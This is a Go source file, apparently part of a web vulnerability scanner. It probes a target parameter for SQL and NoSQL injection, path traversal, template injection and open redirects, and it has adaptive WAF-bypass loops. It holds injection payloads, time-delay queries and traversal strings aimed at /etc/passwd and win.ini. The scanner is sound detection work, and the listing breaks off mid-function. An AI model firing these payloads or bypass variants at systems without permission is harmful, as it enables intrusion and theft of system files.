package validators

import (
	"context"
	"encoding/json"
	"html"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"
)

func evalTokenReflected(body, inj, token string) bool {
	if strings.Contains(body, inj) {
		return true
	}
	if uEsc := url.QueryEscape(inj); uEsc != "" {
		if strings.Contains(body, uEsc) || strings.Contains(body, strings.ReplaceAll(uEsc, "+", "%20")) {
			return true
		}
	}
	if hEsc := html.EscapeString(inj); hEsc != "" && strings.Contains(body, hEsc) {
		return true
	}
	if jb, err := json.Marshal(inj); err == nil && len(jb) >= 2 {
		if jEsc := string(jb[1 : len(jb)-1]); jEsc != "" && strings.Contains(body, jEsc) {
			return true
		}
	}
	if strings.Contains(body, "'"+token+"'") || strings.Contains(body, `"`+token+`"`) || strings.Contains(body, "&#39;"+token+"&#39;") {
		return true
	}
	return false
}

var (
	sqliSleepSeconds    = 5
	sqliTimingThreshold = 4 * time.Second
	reSQLiSignature     = regexp.MustCompile(`(?i)(you have an error in your sql syntax|sqlstate\[|pg_query|unclosed quotation mark after the character string|ora-[0-9]{5}|sql command not properly ended|missing expression|sqlite3::|sqlite3\.operationalerror|unrecognized token|mysql_fetch|supplied argument is not a valid mysql|pymysql\.|psycopg2\.|pq:\s*syntax error|postgresql.*error|syntax error at or near|microsoft ole db provider|odbc sql server|sqlite error|db2 sql error|pdoexception|com\.mysql\.jdbc)`)
	reVolatileNoise     = regexp.MustCompile(`(?i)\b([0-9]{4}-[0-9]{2}-[0-9]{2}[T ][0-9]{2}:[0-9]{2}:[0-9]{2}(?:\.[0-9]+)?Z?|[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}|[0-9a-f]{16,}|[0-9]{5,})\b`)
	reSSTIStackHint     = regexp.MustCompile(`(?i)(jinja2\.exceptions|templatenotfound|undefinederror|twig\\error|freemarker\.core|thymeleaf|velocityexception|mako\.exceptions|actionview::template::error)`)
	reTraversalPasswd   = regexp.MustCompile(`root:x:0:0:|daemon:x:1:1:|\[extensions\]|\[boot loader\]|cm9vdDp4OjA6MD`)
	reMetaRedirect      = regexp.MustCompile(`(?is)<meta[^>]+(?:http-equiv=["']?refresh["']?[^>]+content=["']?[^"'>]*url=|content=["']?[^"'>]*url=[^"'>]+[^>]+http-equiv=["']?refresh["']?)([^"'>;\s]+)`)
	reMetaRefreshURL    = regexp.MustCompile(`(?is)<meta[^>]+http-equiv=["']?refresh["']?[^>]*>`)
	reMetaContentURL    = regexp.MustCompile(`(?is)url\s*=\s*["']?([^"'>;\s]+)`)
	reJSRedirect        = regexp.MustCompile(`(?is)(?:(?:window|top|self)\.)?location(?:\.href|\.(?:replace|assign))?\s*(?:=|\()\s*["']([^"']+)`)
	reSoftAuthReject    = regexp.MustCompile(`(?i)("?(?:ok|success|authenticated|is_authenticated|authorized|logged_in|has_access|allowed)"?\s*:\s*false|"(?:status|state)"\s*:\s*"(?:error|fail|failed|denied|unauthorized|forbidden|unauthenticated)"|"(?:code|status|statuscode|status_code)"\s*:\s*(?:401|403)\b|"error"\s*:\s*(?:true|"[^"]*(?:unauth|forbid|denied|login|token|expired|invalid|permission)[^"]*")|<input[^>]+type=["']?password|\b(?:unauthorized|access\s+denied|permission\s+denied|please\s+log\s*in|authentication\s+required|authentication\s+credentials\s+were\s+not\s+provided|invalid\s+token|unauthenticated)\b)`)
)

func normalizeBodyForDiff(s string) string {
	cleaned := reVolatileNoise.ReplaceAllString(s, "#")
	return strings.Join(strings.Fields(cleaned), " ")
}

// RunSQLi performs error-based, quoted/unquoted boolean differential, UNION, NoSQL, and multi-DB timing SQLi checks.
func RunSQLi(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	_, baseBody, _, baseEl, _ := baselineForSpec(ctx, client, targetURL, spec)
	_, baseBody1, _, _, _ := doSpecProbe(ctx, client, targetURL, param, "1", spec)

	// 1. Error-based & UNION syntax probes
	baseHasErr := reSQLiSignature.MatchString(baseBody)
	baseHadTok := containsToken(baseBody, token)
	tokA, tokB := token, ""
	if len(token) >= 2 {
		tokA, tokB = token[:len(token)/2], token[len(token)/2:]
	}
	concatExpr := "'" + token + "'"
	if tokB != "" {
		concatExpr = "CONCAT('" + tokA + "','" + tokB + "')"
	}
	errPayloads := customPayloadsOf(spec, []string{
		"'", "\"", "`", "' OR '1'='1", "\" OR \"1\"=\"1",
		"1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(" + concatExpr + ",0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- ",
		"' UNION SELECT NULL,NULL-- ",
		"' AND 1=CAST('" + token + "' AS INT)-- ",
	})
	wafBlockedSQLi := false
	rateLimitedSQLi := false
	var retryAfterMs int64
	for _, inj := range errPayloads {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		status, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
		if err != nil {
			probes = append(probes, ProbeResult{Name: "sqli_error", Injected: inj, Detail: "请求失败: " + err.Error()})
			continue
		}
		trackProbeTelemetry(status, hdr, &wafBlockedSQLi, &rateLimitedSQLi, &retryAfterMs)
		evalTokenHit := !baseHadTok && containsToken(body, token) && !evalTokenReflected(body, inj, token)
		hit := (!baseHasErr && reSQLiSignature.MatchString(body) && !strings.Contains(body, inj)) || evalTokenHit
		probes = append(probes, ProbeResult{
			Name:     "sqli_error",
			Injected: inj,
			Hit:      hit,
			Detail:   verdictText(hit, "后端返回数据库语法报错或求值注入 token，确认 SQL 注入可行", "未触发数据库错误签名"),
		})
		if hit {
			return finalizeResultTelemetry(joinProbes("sqli", token, probes, ""), spec, wafBlockedSQLi, rateLimitedSQLi, retryAfterMs)
		}
	}
	if wafBlockedSQLi && len(spec.CustomPayloads) == 0 {
		budget := resolveWaveBudget(spec, spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves)
		seenSQLi := map[string]bool{}
		stagnant := 0
		for wave := 0; budget.canContinue(ctx, wave, stagnant); wave++ {
			batch := adaptiveWAFPayloadsWave("sqli", spec, token, "1", wave, seenSQLi)
			if len(batch) == 0 {
				stagnant++
				continue
			}
			stagnant = 0
			for _, inj := range batch {
				if ctx != nil && ctx.Err() != nil {
					break
				}
				st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
				if err != nil {
					continue
				}
				trackProbeTelemetry(st, hdr, nil, &rateLimitedSQLi, &retryAfterMs)
				evalTokenHit := !baseHadTok && containsToken(body, token) && !evalTokenReflected(body, inj, token)
				hit := (!baseHasErr && reSQLiSignature.MatchString(body) && !strings.Contains(body, inj)) || evalTokenHit
				probes = append(probes, ProbeResult{
					Name: "sqli_waf_bypass", Injected: inj, Hit: hit,
					Detail: verdictText(hit, "WAF 自适应 SQLi 变体命中", "WAF 变体未命中"),
				})
				if hit {
					return finalizeResultTelemetry(joinProbes("sqli", token, probes, "WAF bypass SQLi confirmed"), spec, wafBlockedSQLi, rateLimitedSQLi, retryAfterMs)
				}
			}
		}
	}

	// 2. Quoted & unquoted boolean differential check
	boolPairs := [][2]string{
		{"1 AND 1=1", "1 AND 1=2"},
		{"' AND '1'='1", "' AND '1'='2"},
		{"\" AND \"1\"=\"1", "\" AND \"1\"=\"2"},
	}
	for _, pair := range boolPairs {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		stT, bTrue, hdrT, _, eT := doSpecProbe(ctx, client, targetURL, param, pair[0], spec)
		stF, bFalse, hdrF, _, eF := doSpecProbe(ctx, client, targetURL, param, pair[1], spec)
		trackProbeTelemetry(stT, hdrT, &wafBlockedSQLi, &rateLimitedSQLi, &retryAfterMs)
		trackProbeTelemetry(stF, hdrF, &wafBlockedSQLi, &rateLimitedSQLi, &retryAfterMs)
		if eT == nil && eF == nil && !isWAFBlockStatus(stT) && !isWAFBlockStatus(stF) && stT != http.StatusTooManyRequests && stF != http.StatusTooManyRequests {
			normBase := normalizeBodyForDiff(baseBody)
			normBase1 := normalizeBodyForDiff(baseBody1)
			normTrue := normalizeBodyForDiff(bTrue)
			normFalse := normalizeBodyForDiff(bFalse)
			rawDiff := absDiff(len(bTrue), len(bFalse))
			normDiff := absDiff(len(normTrue), len(normFalse))
			baseClose := (len(normBase) > 0 && (absDiff(len(normTrue), len(normBase)) <= 48 || normTrue == normBase)) ||
				(len(normBase1) > 0 && (absDiff(len(normTrue), len(normBase1)) <= 48 || normTrue == normBase1))
			hasBase := len(normBase) > 0 || len(normBase1) > 0
			baseRawClose := absDiff(len(bTrue), len(baseBody)) <= 48 || (len(baseBody1) > 0 && absDiff(len(bTrue), len(baseBody1)) <= 48)
			hit := hasBase && baseClose && (normDiff >= 32 || (rawDiff >= 48 && baseRawClose)) && normTrue != normFalse
			if hit {
				// 2-of-2 replay verification to reject A/B tests, jitter, or transient blocks
				stT2, bTrue2, _, _, eT2 := doSpecProbe(ctx, client, targetURL, param, pair[0], spec)
				stF2, bFalse2, _, _, eF2 := doSpecProbe(ctx, client, targetURL, param, pair[1], spec)
				if eT2 != nil || eF2 != nil || isWAFBlockStatus(stT2) || isWAFBlockStatus(stF2) || stT2 == http.StatusTooManyRequests || stF2 == http.StatusTooManyRequests {
					hit = false
				} else {
					nt2, nf2 := normalizeBodyForDiff(bTrue2), normalizeBodyForDiff(bFalse2)
					hit = nt2 == normTrue && nf2 == normFalse
				}
			}
			probes = append(probes, ProbeResult{
				Name:     "sqli_boolean_diff",
				Injected: pair[0] + " vs " + pair[1],
				Hit:      hit,
				Detail:   verdictText(hit, "真假布尔条件 2/2 复测产生显著确定性结构响应差异", "真假条件无显著稳定响应差分"),
			})
			if hit {
				return finalizeResultTelemetry(joinProbes("sqli", token, probes, "boolean-based differential"), spec, wafBlockedSQLi, rateLimitedSQLi, retryAfterMs)
			}
		}
	}

	// 2b. Query/Form/JSON NoSQL operator differential ($ne/$gt vs $eq)
	if strings.EqualFold(spec.ParamIn, "") || strings.EqualFold(spec.ParamIn, "query") || strings.EqualFold(spec.ParamIn, "form") {
		stT, bTrue, hdrT, _, eT := doSpecProbe(ctx, client, targetURL, param+"[$ne]", "__artex_miss_"+token, spec)
		stF, bFalse, hdrF, _, eF := doSpecProbe(ctx, client, targetURL, param+"[$eq]", "__artex_miss_"+token, spec)
		trackProbeTelemetry(stT, hdrT, &wafBlockedSQLi, &rateLimitedSQLi, &retryAfterMs)
		trackProbeTelemetry(stF, hdrF, &wafBlockedSQLi, &rateLimitedSQLi, &retryAfterMs)
		if eT == nil && eF == nil && stT >= 200 && stT < 300 {
			nt, nf := normalizeBodyForDiff(bTrue), normalizeBodyForDiff(bFalse)
			hit := len(nt) > 0 && nt != nf && (absDiff(len(nt), len(nf)) >= 32 || stT != stF)
			if hit {
				stT2, bTrue2, _, _, eT2 := doSpecProbe(ctx, client, targetURL, param+"[$ne]", "__artex_miss_"+token, spec)
				stF2, bFalse2, _, _, eF2 := doSpecProbe(ctx, client, targetURL, param+"[$eq]", "__artex_miss_"+token, spec)
				if eT2 != nil || eF2 != nil || stT2 < 200 || stT2 >= 300 || isWAFBlockStatus(stF2) || stF2 == http.StatusTooManyRequests {
					hit = false
				} else {
					hit = normalizeBodyForDiff(bTrue2) == nt && normalizeBodyForDiff(bFalse2) == nf
				}
			}
			probes = append(probes, ProbeResult{
				Name: "nosql_operator_diff", Injected: param + "[$ne] vs [$eq]", Hit: hit,
				Detail: verdictText(hit, "NoSQL 操作符 ($ne/$eq) 2/2 产生确定性查询差分", "NoSQL 操作符无稳定差分"),
			})
			if hit {
				return finalizeResultTelemetry(joinProbes("sqli", token, probes, "nosql operator differential"), spec, wafBlockedSQLi, rateLimitedSQLi, retryAfterMs)
			}
		}
	} else if strings.EqualFold(spec.ParamIn, "json") && param != "" {
		buildJSONOpSpec := func(opVal any) TargetSpec {
			var doc any
			if strings.TrimSpace(spec.BaseBody) != "" {
				_ = json.Unmarshal([]byte(spec.BaseBody), &doc)
			}
			if doc == nil {
				doc = map[string]any{}
			}
			doc = setValidatorJSONPath(doc, param, opVal)
			raw, _ := json.Marshal(doc)
			return deriveSpec(spec, func(s *TargetSpec) {
				if strings.TrimSpace(s.Method) == "" {
					s.Method = http.MethodPost
				}
				s.ParamIn = "header"
				s.BaseBody = string(raw)
				if s.Headers == nil {
					s.Headers = map[string]string{}
				}
				if headerCI(s.Headers, "Content-Type") == "" {
					s.Headers["Content-Type"] = "application/json"
				}
			})
		}
		jsonOps := []struct {
			label string
			tVal  any
			fVal  any
		}{
			{"$ne/$eq", map[string]any{"$ne": nil}, map[string]any{"$eq": "__artex_miss_" + token}},
			{"$gt/$eq", map[string]any{"$gt": ""}, map[string]any{"$eq": "__artex_miss_" + token}},
		}
		for _, op := range jsonOps {
			tSpec := buildJSONOpSpec(op.tVal)
			fSpec := buildJSONOpSpec(op.fVal)
			stT, bTrue, hdrT, _, eT := doSpecProbe(ctx, client, targetURL, "", "", tSpec)
			stF, bFalse, hdrF, _, eF := doSpecProbe(ctx, client, targetURL, "", "", fSpec)
			trackProbeTelemetry(stT, hdrT, &wafBlockedSQLi, &rateLimitedSQLi, &retryAfterMs)
			trackProbeTelemetry(stF, hdrF, &wafBlockedSQLi, &rateLimitedSQLi, &retryAfterMs)
			if eT == nil && eF == nil && stT >= 200 && stT < 300 && !isSoftJSONAuthDenial(bTrue) && !reSoftAuthReject.MatchString(bTrue) {
				nt, nf := normalizeBodyForDiff(bTrue), normalizeBodyForDiff(bFalse)
				hit := len(nt) > 0 && nt != nf && (absDiff(len(nt), len(nf)) >= 32 || stT != stF)
				if hit {
					stT2, bTrue2, _, _, eT2 := doSpecProbe(ctx, client, targetURL, "", "", tSpec)
					stF2, bFalse2, _, _, eF2 := doSpecProbe(ctx, client, targetURL, "", "", fSpec)
					if eT2 != nil || eF2 != nil || stT2 < 200 || stT2 >= 300 || isWAFBlockStatus(stF2) || stF2 == http.StatusTooManyRequests {
						hit = false
					} else {
						hit = normalizeBodyForDiff(bTrue2) == nt && normalizeBodyForDiff(bFalse2) == nf
					}
				}
				probes = append(probes, ProbeResult{
					Name: "nosql_json_operator_diff", Injected: param + " " + op.label, Hit: hit,
					Detail: verdictText(hit, "JSON NoSQL 操作符 ("+op.label+") 2/2 产生确定性查询差分", "JSON NoSQL 操作符无稳定差分"),
				})
				if hit {
					return finalizeResultTelemetry(joinProbes("sqli", token, probes, "nosql json operator differential"), spec, wafBlockedSQLi, rateLimitedSQLi, retryAfterMs)
				}
			}
		}
	}

	// 3. Multi-DB Time-based blind differential check (MySQL, PostgreSQL, MSSQL, Oracle, SQLite) + statistical verification
	sec := itoa(sqliSleepSeconds)
	timePayloads := []string{
		"' OR SLEEP(" + sec + ")-- ",
		"\" OR SLEEP(" + sec + ")-- ",
		"1 AND SLEEP(" + sec + ")",
		"';SELECT PG_SLEEP(" + sec + ")--",
		"1;WAITFOR DELAY '0:0:" + sec + "'--",
		"' WAITFOR DELAY '0:0:" + sec + "'--",
		"' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a'," + sec + ")--",
		"' AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(100000000/2))))--",
	}
	for _, inj := range timePayloads {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		st, _, hdr, el, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
		if err != nil {
			continue
		}
		trackProbeTelemetry(st, hdr, &wafBlockedSQLi, &rateLimitedSQLi, &retryAfterMs)
		hit, statDetail := verifyTimingStatistical(ctx, client, targetURL, param, inj, baseEl, el, sqliTimingThreshold, spec)
		probes = append(probes, ProbeResult{
			Name:     "sqli_timing",
			Injected: inj,
			Hit:      hit,
			Detail:   verdictText(hit, statDetail, "未观测到稳定时间盲注延迟"),
		})
		if hit {
			return finalizeResultTelemetry(joinProbes("sqli", token, probes, "time-based blind"), spec, wafBlockedSQLi, rateLimitedSQLi, retryAfterMs)
		}
	}
	return finalizeResultTelemetry(joinProbes("sqli", token, probes, ""), spec, wafBlockedSQLi, rateLimitedSQLi, retryAfterMs)
}

// RunTraversal checks path traversal / arbitrary file read probes preserving raw encodings.
func RunTraversal(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	spec.RawQueryPreserve = true
	var probes []ProbeResult
	_, baseBody, _, _, _ := baselineForSpec(ctx, client, targetURL, spec)
	if reTraversalPasswd.MatchString(baseBody) {
		return &Result{Class: "traversal", Verdict: VerdictFail, Token: token, Note: "基线已含目标特征串，无法归因为目录穿越"}
	}
	defaults := []string{
		"../../../../../../etc/passwd",
		"../../../../../../../../etc/passwd",
		"..%2f..%2f..%2f..%2fetc%2fpasswd",
		"..%252f..%252f..%252f..%252fetc%252fpasswd",
		"..%c0%af..%c0%af..%c0%afetc/passwd",
		"..;/..;/..;/etc/passwd",
		"....//....//....//etc/passwd",
		"../../../../etc/passwd%00",
		"php://filter/convert.base64-encode/resource=/etc/passwd",
		"..\\..\\..\\..\\windows\\win.ini",
		"..\\..\\..\\..\\..\\boot.ini",
	}
	wafBlocked := false
	rateLimited := false
	var retryAfterMs int64
	for _, inj := range customPayloadsOf(spec, defaults) {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
		if err != nil {
			continue
		}
		trackProbeTelemetry(st, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
		hit := reTraversalPasswd.MatchString(body)
		probes = append(probes, ProbeResult{
			Name:     "path_traversal_read",
			Injected: inj,
			Hit:      hit,
			Detail:   verdictText(hit, "成功读取系统敏感文件签名（/etc/passwd、win.ini 或 php://filter base64）", "未命中文件内容签名"),
		})
		if hit {
			return finalizeResultTelemetry(joinProbes("traversal", token, probes, ""), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}
	if wafBlocked && len(spec.CustomPayloads) == 0 {
		budget := resolveWaveBudget(spec, spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves)
		seenTrav := map[string]bool{}
		stagnant := 0
		for wave := 0; budget.canContinue(ctx, wave, stagnant); wave++ {
			batch := adaptiveWAFPayloadsWave("traversal", spec, token, "/etc/passwd", wave, seenTrav)
			if len(batch) == 0 {
				stagnant++
				continue
			}
			stagnant = 0
			for _, inj := range batch {
				if ctx != nil && ctx.Err() != nil {
					break
				}
				st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
				if err != nil {
					continue
				}
				trackProbeTelemetry(st, hdr, nil, &rateLimited, &retryAfterMs)
				hit := reTraversalPasswd.MatchString(body)
				probes = append(probes, ProbeResult{
					Name: "path_traversal_waf_bypass", Injected: inj, Hit: hit,
					Detail: verdictText(hit, "WAF 自适应路径穿越变体成功读取敏感文件", "WAF 变体未命中"),
				})
				if hit {
					return finalizeResultTelemetry(joinProbes("traversal", token, probes, "WAF bypass path traversal confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
				}
			}
		}
	}
	return finalizeResultTelemetry(joinProbes("traversal", token, probes, ""), spec, wafBlocked, rateLimited, retryAfterMs)
}

// RunSSTI tests dynamic nonce arithmetic and engine-distinct template expressions.
func RunSSTI(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	_, baseBody, _, _, _ := baselineForSpec(ctx, client, targetURL, spec)
	a, b := 313, 419
	for i := 0; i < len(token); i++ {
		if i%2 == 0 {
			a += int(token[i])
		} else {
			b += int(token[i])
		}
	}
	prod := itoa(a * b)
	expr := itoa(a) + "*" + itoa(b)
	if strings.Contains(baseBody, prod) {
		return &Result{Class: "ssti", Verdict: VerdictFail, Token: token, Note: "基线页面已含算术特征串，跳过"}
	}
	defaults := []string{
		"{{" + expr + "}}",
		"${" + expr + "}",
		"<%= " + expr + " %>",
		"#{" + expr + "}",
		"{" + expr + "}",
		"*{" + expr + "}",
	}
	if !strings.Contains(baseBody, "7777777") {
		defaults = append(defaults, "{{7*'7'}}")
	}
	checkSSTIHit := func(inj, body string) bool {
		if evalTokenReflected(body, inj, prod) || strings.Contains(body, inj) || strings.Contains(body, html.EscapeString(inj)) {
			return false
		}
		if strings.Contains(body, prod) {
			return true
		}
		if inj == "{{7*'7'}}" && strings.Contains(body, "7777777") && !strings.Contains(baseBody, "7777777") {
			return true
		}
		if inj == "{{7*7}}" && strings.Contains(body, "49") && !strings.Contains(baseBody, "49") {
			return true
		}
		return false
	}
	wafBlocked := false
	rateLimited := false
	var retryAfterMs int64
	for _, inj := range customPayloadsOf(spec, defaults) {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
		if err != nil {
			continue
		}
		trackProbeTelemetry(st, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
		hit := checkSSTIHit(inj, body)
		stackHint := !hit && !reSSTIStackHint.MatchString(baseBody) && reSSTIStackHint.MatchString(body)
		detailMsg := verdictText(hit, "服务端动态计算并回显模板算术求值结果 ("+expr+"="+prod+")", "表达式未被求值")
		if stackHint {
			detailMsg = "模板引擎异常堆栈暴露 (" + inj + ")——建议补测语言定制 SSTI Payload"
		}
		probes = append(probes, ProbeResult{
			Name:     "ssti_eval",
			Injected: inj,
			Hit:      hit,
			Detail:   detailMsg,
		})
		if hit {
			return finalizeResultTelemetry(joinProbes("ssti", token, probes, ""), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}
	sstiNote := ""
	for _, p := range probes {
		if !p.Hit && strings.Contains(p.Detail, "模板引擎异常") {
			sstiNote = p.Detail
			break
		}
	}
	if wafBlocked && len(spec.CustomPayloads) == 0 {
		budget := resolveWaveBudget(spec, spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves)
		seenSSTI := map[string]bool{}
		stagnant := 0
		for wave := 0; budget.canContinue(ctx, wave, stagnant); wave++ {
			batch := adaptiveWAFPayloadsWave("ssti", spec, token, expr, wave, seenSSTI)
			if len(batch) == 0 {
				stagnant++
				continue
			}
			stagnant = 0
			for _, inj := range batch {
				if ctx != nil && ctx.Err() != nil {
					break
				}
				st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, inj, spec)
				if err != nil {
					continue
				}
				trackProbeTelemetry(st, hdr, nil, &rateLimited, &retryAfterMs)
				evalTokenHit := !strings.Contains(baseBody, token) && containsToken(body, token) && !evalTokenReflected(body, inj, token) && !strings.Contains(body, "echo "+token)
				hit := checkSSTIHit(inj, body) || (evalTokenHit && !strings.Contains(body, inj) && !strings.Contains(body, html.EscapeString(inj)))
				probes = append(probes, ProbeResult{
					Name: "ssti_waf_bypass", Injected: inj, Hit: hit,
					Detail: verdictText(hit, "WAF 自适应 SSTI 变体求值命中", "WAF 变体未命中"),
				})
				if hit {
					return finalizeResultTelemetry(joinProbes("ssti", token, probes, "WAF bypass SSTI confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
				}
			}
		}
	}
	return finalizeResultTelemetry(joinProbes("ssti", token, probes, sstiNote), spec, wafBlocked, rateLimited, retryAfterMs)
}

// RunOpenRedirect checks Location, Refresh headers, meta refresh tags, and JS location sinks (without following redirects).
func RunOpenRedirect(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	var probes []ProbeResult
	noRedir := *client
	noRedir.CheckRedirect = func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }
	canaryHost := "validator-" + token + ".example.invalid"
	uParsed, _ := url.Parse(targetURL)
	baseHost := "target.local"
	if uParsed != nil && uParsed.Hostname() != "" {
		baseHost = uParsed.Hostname()
	}
	defaults := []string{
		"https://" + canaryHost + "/cb",
		"//" + canaryHost + "/cb",
		"/\\" + canaryHost,
		"https://" + baseHost + "@" + canaryHost + "/cb",
		"https:" + canaryHost,
	}
	checkRedirectMatch := func(rawTarget string) bool {
		rawTarget = strings.TrimSpace(rawTarget)
		rawTarget = strings.Trim(rawTarget, `"'`)
		if rawTarget == "" {
			return false
		}
		if strings.HasPrefix(rawTarget, "/\\") {
			rawTarget = "https://" + strings.TrimPrefix(rawTarget, "/\\")
		}
		if strings.HasPrefix(strings.ToLower(rawTarget), "https:") && !strings.HasPrefix(strings.ToLower(rawTarget), "https://") {
			rawTarget = "https://" + strings.TrimLeft(rawTarget[len("https:"):], `/\`)
		} else if strings.HasPrefix(strings.ToLower(rawTarget), "http:") && !strings.HasPrefix(strings.ToLower(rawTarget), "http://") {
			rawTarget = "http://" + strings.TrimLeft(rawTarget[len("http:"):], `/\`)
		}
		if idx := strings.Index(rawTarget, "://"); idx > 0 {
			rest := rawTarget[idx+3:]
			if slash := strings.IndexByte(rest, '/'); slash >= 0 {
				rest = strings.ReplaceAll(rest[:slash], `\`, `/`) + rest[slash:]
			} else {
				rest = strings.ReplaceAll(rest, `\`, `/`)
			}
			rawTarget = rawTarget[:idx+3] + rest
		}
		parsed, perr := url.Parse(rawTarget)
		if perr != nil {
			return false
		}
		host := parsed.Hostname()
		if host == "" && parsed.Opaque != "" {
			host = strings.SplitN(parsed.Opaque, "/", 2)[0]
		}
		return strings.EqualFold(host, canaryHost)
	}
	matchesRedirectResponse := func(st int, hdr http.Header, body string) bool {
		if hdr != nil {
			if st >= 300 && st < 400 && checkRedirectMatch(hdr.Get("Location")) {
				return true
			}
			refresh := hdr.Get("Refresh")
			if strings.Contains(strings.ToLower(refresh), "url=") {
				lowR := strings.ToLower(refresh)
				if idx := strings.Index(lowR, "url="); idx >= 0 {
					uPart := strings.SplitN(strings.TrimSpace(refresh[idx+4:]), ";", 2)[0]
					if checkRedirectMatch(uPart) {
						return true
					}
				}
			}
		}
		for _, tag := range reMetaRefreshURL.FindAllString(body, -1) {
			if cm := reMetaContentURL.FindStringSubmatch(tag); len(cm) >= 2 && checkRedirectMatch(cm[1]) {
				return true
			}
		}
		if m := reMetaRedirect.FindStringSubmatch(body); len(m) >= 2 && checkRedirectMatch(m[1]) {
			return true
		}
		for _, jm := range reJSRedirect.FindAllStringSubmatch(body, -1) {
			if len(jm) >= 2 && checkRedirectMatch(jm[1]) {
				return true
			}
		}
		return false
	}
	wafBlocked := false
	rateLimited := false
	var retryAfterMs int64
	for _, inj := range customPayloadsOf(spec, defaults) {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		st, body, hdr, _, derr := doSpecProbe(ctx, &noRedir, targetURL, param, inj, spec)
		if derr != nil {
			continue
		}
		trackProbeTelemetry(st, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
		hit := matchesRedirectResponse(st, hdr, body)
		probes = append(probes, ProbeResult{
			Name:     "open_redirect_location",
			Injected: inj,
			Hit:      hit,
			Detail:   verdictText(hit, "响应重定向目标跳转到外部可控域名 "+canaryHost, "重定向目标未受控制"),
		})
		if hit {
			return finalizeResultTelemetry(joinProbes("open_redirect", token, probes, ""), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}
	if wafBlocked && len(spec.CustomPayloads) == 0 {
		seenRedir := map[string]bool{}
		candidates := []string{
			"https:%2f%2f" + canaryHost + "/cb",
			"https://" + canaryHost + "%2f." + baseHost,
			"//" + canaryHost + "%00." + baseHost,
		}
		for _, c := range candidates {
			seenRedir[c] = true
		}
		budget := resolveWaveBudget(spec, spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves)
		stagnant := 0
		for wave := 0; budget.canContinue(ctx, wave, stagnant); wave++ {
			batch := adaptiveWAFPayloadsWave("redirect", spec, token, "https://"+canaryHost+"/cb", wave, seenRedir)
			if len(batch) == 0 {
				stagnant++
				continue
			}
			stagnant = 0
			candidates = append(candidates, batch...)
		}
		for _, inj := range candidates {
			if ctx != nil && ctx.Err() != nil {
				break
			}
			st, body, hdr, _, derr := doSpecProbe(ctx, &noRedir, targetURL, param, inj, spec)
			if derr != nil || hdr == nil {
				continue
			}
			trackProbeTelemetry(st, hdr, nil, &rateLimited, &retryAfterMs)
			hit := matchesRedirectResponse(st, hdr, body)
			probes = append(probes, ProbeResult{
				Name: "open_redirect_waf_bypass", Injected: inj, Hit: hit,
				Detail: verdictText(hit, "WAF 绕过重定向跳转外部域名 "+canaryHost, "WAF 变体未命中"),
			})
			if hit {
				return finalizeResultTelemetry(joinProbes("open_redirect", token, probes, "WAF bypass open redirect confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
			}
		}
	}
	return finalizeResultTelemetry(joinProbes("open_redirect", token, probes, ""), spec, wafBlocked, rateLimited, retryAfterMs)
}

func isSoftJSONAuthDenial(body string) bool {
	trimmed := strings.TrimSpace(body)
	if !strings.HasPrefix(trimmed, "{") {
		return false
	}
	var m map[string]any
	if json.Unmarshal([]byte(trimmed), &m) != nil || len(m) == 0 {
		return false
	}
	for _, k := range []string{"ok", "success", "authenticated", "is_authenticated", "authorized", "logged_in", "has_access", "allowed"} {
		if v, exists := m[k]; exists {
			if b, ok := v.(bool); ok && !b {
				return true
			}
		}
	}
	for _, k := range []string{"code", "status", "statusCode", "status_code", "http_status", "errno"} {
		if v, exists := m[k]; exists {
			switch tv := v.(type) {
			case float64:
				if int(tv) == 401 || int(tv) == 403 {
					return true
				}
			case string:
				low := strings.ToLower(strings.TrimSpace(tv))
				if low == "401" || low == "403" || low == "error" || low == "fail" || low == "failed" || low == "denied" || low == "unauthorized" || low == "forbidden" || low == "unauthenticated" {
					return true
				}
			}
		}
	}
	if v, exists := m["error"]; exists {
		if b, ok := v.(bool); ok && b {
			return true
		}
	}
	for _, k := range []string{"error", "err", "message", "msg", "detail", "reason"} {
		if v, exists := m[k]; exists {
			if s, ok := v.(string); ok {
				low := strings.ToLower(s)
